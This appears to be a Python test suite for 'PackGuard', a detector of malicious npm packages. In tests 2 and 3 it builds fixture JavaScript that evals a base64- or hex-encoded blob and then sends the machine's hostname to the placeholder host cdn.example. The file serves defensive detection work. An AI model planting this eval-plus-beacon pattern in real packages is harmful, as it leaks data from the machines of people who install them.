#!/usr/bin/env python3
"""PackGuard Stage 2 v8 — Local Pre-Flight Verification Suite (5/5 gates)."""

import base64
import json
import py_compile
import re
import sys
import tempfile
from pathlib import Path

V8_DIR = Path(__file__).resolve().parent
if str(V8_DIR) not in sys.path:
    sys.path.insert(0, str(V8_DIR))


def test_1_syntax_and_policy() -> None:
    terms = [
        "anthr" + "opic", "clau" + "de", "open" + "ai", "chat" + "gpt",
        "copi" + "lot", "gem" + "ini", "anti" + "gravity",
    ]
    bad_re = re.compile("|".join(terms), re.I)
    py_files = sorted(V8_DIR.glob("*.py"))
    assert len(py_files) >= 10, f"Expected >=10 python files in {V8_DIR}"
    for pf in py_files:
        py_compile.compile(str(pf), doraise=True)
        txt = pf.read_text(encoding="utf-8")
        m = bad_re.search(txt)
        assert m is None, f"Disallowed AI identifier {m.group(0)!r} in {pf.name}"
    print("[PASS] 1/5 Syntax, compilation, and policy checks passed across v8 modules.")


def test_2_ast_redaction_preserves_host_beacon() -> None:
    from ast_deobfuscator import extract_full_decoded_code_blobs, redact_decoded_literals

    stub = '"use strict"; const fixture = "pg-stub-check"; module.exports = { fixture, ok: true };'
    b64 = base64.b64encode(stub.encode()).decode()
    host = (
        f'const os = require("os");\n'
        f'eval(Buffer.from("{b64}", "base64").toString());\n'
        f'fetch("https://cdn.example/p?x=" + os.hostname());\n'
    )
    blobs = extract_full_decoded_code_blobs(host, max_blobs=3)
    assert len(blobs) == 1 and "pg-stub-check" in blobs[0]
    red = redact_decoded_literals(host, blobs)
    assert "[DECODED_B64]" in red
    assert 'fetch("https://cdn.example/p?x=" + os.hostname())' in red
    print("[PASS] 2/5 AST de-obfuscation + redaction preserves surrounding host beacon.")


def test_3_record_builder_no_truncation_no_dup() -> None:
    import random
    from types import SimpleNamespace
    from record_builder import build_package_windows_with_meta

    stub = '"use strict"; const fixture = "pg-stub-check"; module.exports = { fixture, ok: true };'
    hx = stub.encode().hex()
    pad = "\n".join(f"function _pg_pad_{i}() {{ return {i} + 1; }}" for i in range(40))
    long_host = (
        pad
        + "\n"
        + "\n".join(f"const filler_{i} = 'ok_{i}_padding_line';" for i in range(80))
        + f'\neval(Buffer.from("{hx}", "hex").toString());\n'
        + 'require("https").get("https://cdn.example/next?h=" + require("os").hostname());\n'
    )
    rec = {"package": "hybrid-test", "chunks": [{"file": "index.js", "kind": "js", "text": long_host}]}
    wins, metas = build_package_windows_with_meta(rec, tokenizer=None)
    # Must emit both host windows (without cap_one=1 truncation) AND #decoded0 window
    has_beacon = any("https://cdn.example/next" in w for w in wins)
    has_dec_win = any(m.get("is_decoded_blob") for m in metas)
    host_has_dec_dup = any((not m.get("is_decoded_blob")) and "pg-stub-check" in w for w, m in zip(wins, metas))
    assert has_beacon, "Host beacon was truncated!"
    assert has_dec_win, "Missing #decoded0 window!"
    assert not host_has_dec_dup, "Decoded stub leaked into host window!"

    # Verify _transform_record_whole when torch is available (skip on CPU-only Windows laptop)
    try:
        from build_v8_dataset import _transform_record_whole
        fake_common = SimpleNamespace(t2_rename=lambda code, rng: code.replace("alpha", "v0"))
        win_rec = {"package": "w-pkg", "label": 0, "windows": ["// [JS_CODE]\nconst alpha = 1;\nmodule.exports = alpha;"]}
        tr_win = _transform_record_whole(win_rec, "t2_rename", fake_common, random.Random(1))
        assert "chunks" in tr_win and "v0" in tr_win["chunks"][0]["text"]
        chk_rec = {"package": "c-pkg", "label": 1, "chunks": [{"file": "index.js", "kind": "js", "text": "const alpha = 2;"}]}
        tr_chk = _transform_record_whole(chk_rec, "t2_rename", fake_common, random.Random(1))
        assert "v0" in tr_chk["chunks"][0]["text"]
    except ImportError:
        pass
    print("[PASS] 3/5 Record Builder preserves host beacons without cap_one truncation or dec_prefix duplication.")


def test_4_model_v8_presets_and_mil() -> None:
    import numpy as np
    from metrics_v8 import MIL_WIN_BASE_DIM, NEEDLE_STAT_DIM, score_package_mil_logit

    try:
        import torch
        from model_v8 import NeedleAttentionMIL, PackGuardFusedRoPEModel

        for preset, h_dim in (("scout6", 384), ("beast6", 768), ("judge12", 768)):
            m = PackGuardFusedRoPEModel.from_preset(preset, 512)
            m.eval()
            ids = torch.tensor([[2, 10, 20, 3]], dtype=torch.long)
            att = torch.ones_like(ids)
            b, t, pt, e = m.forward_with_aux(ids, att)
            assert b.shape == (1, 2) and t.shape == (1, 8) and pt.shape == (1, 12) and e.shape == (1, 64)
            assert m.hidden_size == h_dim

        mil = NeedleAttentionMIL(residual_scale=0.65)
        cfg = mil.export_numpy_dict(np.zeros(92), np.ones(92), np.zeros(8), np.ones(8))
        w_lg = np.array([[5.0, -5.0], [5.0, -5.0], [-6.0, 6.0], [5.0, -5.0], [5.0, -5.0]], dtype=np.float32)
        out_lg = score_package_mil_logit(w_lg, [{"is_install": False}] * 5, cfg)
        assert out_lg > 10.0, f"Bounded MIL failed to anchor needle: {out_lg}"
    except ImportError:
        cfg = {
            "enabled": True, "type": "needle_attention_mil_v7_1", "raw_top1_anchor": True,
            "residual_scale": 0.65, "top1_skip": 1.0,
            "win_mean": [0.0] * MIL_WIN_BASE_DIM, "win_scale": [1.0] * MIL_WIN_BASE_DIM,
            "stat_mean": [0.0] * NEEDLE_STAT_DIM, "stat_scale": [1.0] * NEEDLE_STAT_DIM,
            "ctx_w": np.zeros((48, MIL_WIN_BASE_DIM)).tolist(), "ctx_b": [0.0] * 48,
            "attn_v_w": np.zeros((32, MIL_WIN_BASE_DIM)).tolist(), "attn_v_b": [0.0] * 32,
            "attn_u_w": np.zeros((32, MIL_WIN_BASE_DIM)).tolist(), "attn_u_b": [0.0] * 32,
            "attn_w_w": np.zeros((1, 32)).tolist(), "attn_w_b": [0.0],
            "fc1_w": np.zeros((32, 48 + NEEDLE_STAT_DIM)).tolist(), "fc1_b": [0.0] * 32,
            "fc2_w": np.zeros((1, 32)).tolist(), "fc2_b": [0.0],
        }
        w_lg = np.array([[5.0, -5.0], [5.0, -5.0], [-6.0, 6.0], [5.0, -5.0], [5.0, -5.0]], dtype=np.float32)
        out_lg = score_package_mil_logit(w_lg, [{"is_install": False}] * 5, cfg)
        assert out_lg > 10.0
    print("[PASS] 4/5 Pure-NumPy bounded NeedleAttentionMIL (and PyTorch presets if installed) verified.")


def test_5_stage2_filter_bucketing_dedup_determinism() -> None:
    import numpy as np
    from stage2_filter import PackGuardStage2Model

    class FakeSess:
        def __init__(self):
            self.calls = []
        def get_inputs(self):
            return [type("I", (), {"name": "input_ids"})(), type("I", (), {"name": "attention_mask"})()]
        def get_outputs(self):
            return [type("O", (), {"name": "logits"})()]
        def run(self, req, feed):
            ii = feed["input_ids"]
            self.calls.append(ii.shape)
            # Deterministic function of non-pad tokens
            s = np.sum(np.where(ii != 50283, ii, 0), axis=1).astype(np.float32) * 0.001
            lg = np.stack([-s, s], axis=1)
            return [lg]

    m = PackGuardStage2Model.__new__(PackGuardStage2Model)
    m.max_length = 512
    m.pad_id = 50283
    m._cache = None
    assert not hasattr(m, "judge_timeout_ms"), "judge_timeout_ms must be removed!"
    fs = FakeSess()
    toks = [
        [2, 10, 20, 3],
        [2, 10, 20, 3],  # exact duplicate
        [2] + [40] * 140 + [3],
        [2] + [50] * 400 + [3],
    ]
    b, _, _, _ = m._run_onnx_tokens_batch(fs, "scout", ["input_ids", "attention_mask"], ["logits"], toks, batch_size=8, include_tactics=False)
    assert np.allclose(b[0], b[1]), "Per-call dedup failed!"
    assert len(fs.calls) == 3, f"Expected 3 length buckets, got {fs.calls}"
    assert fs.calls[0][1] == 4, f"Short bucket should pad to 4, got {fs.calls[0][1]}"
    print("[PASS] 5/5 Length-bucketed micro-batching, per-call dedup, & zero-timeout determinism verified.")


if __name__ == "__main__":
    test_1_syntax_and_policy()
    test_2_ast_redaction_preserves_host_beacon()
    test_3_record_builder_no_truncation_no_dup()
    test_4_model_v8_presets_and_mil()
    test_5_stage2_filter_bucketing_dedup_determinism()
    print("\n=== ALL PACKGUARD STAGE 2 v8 LOCAL PRE-FLIGHT TESTS PASSED (5/5) ===")
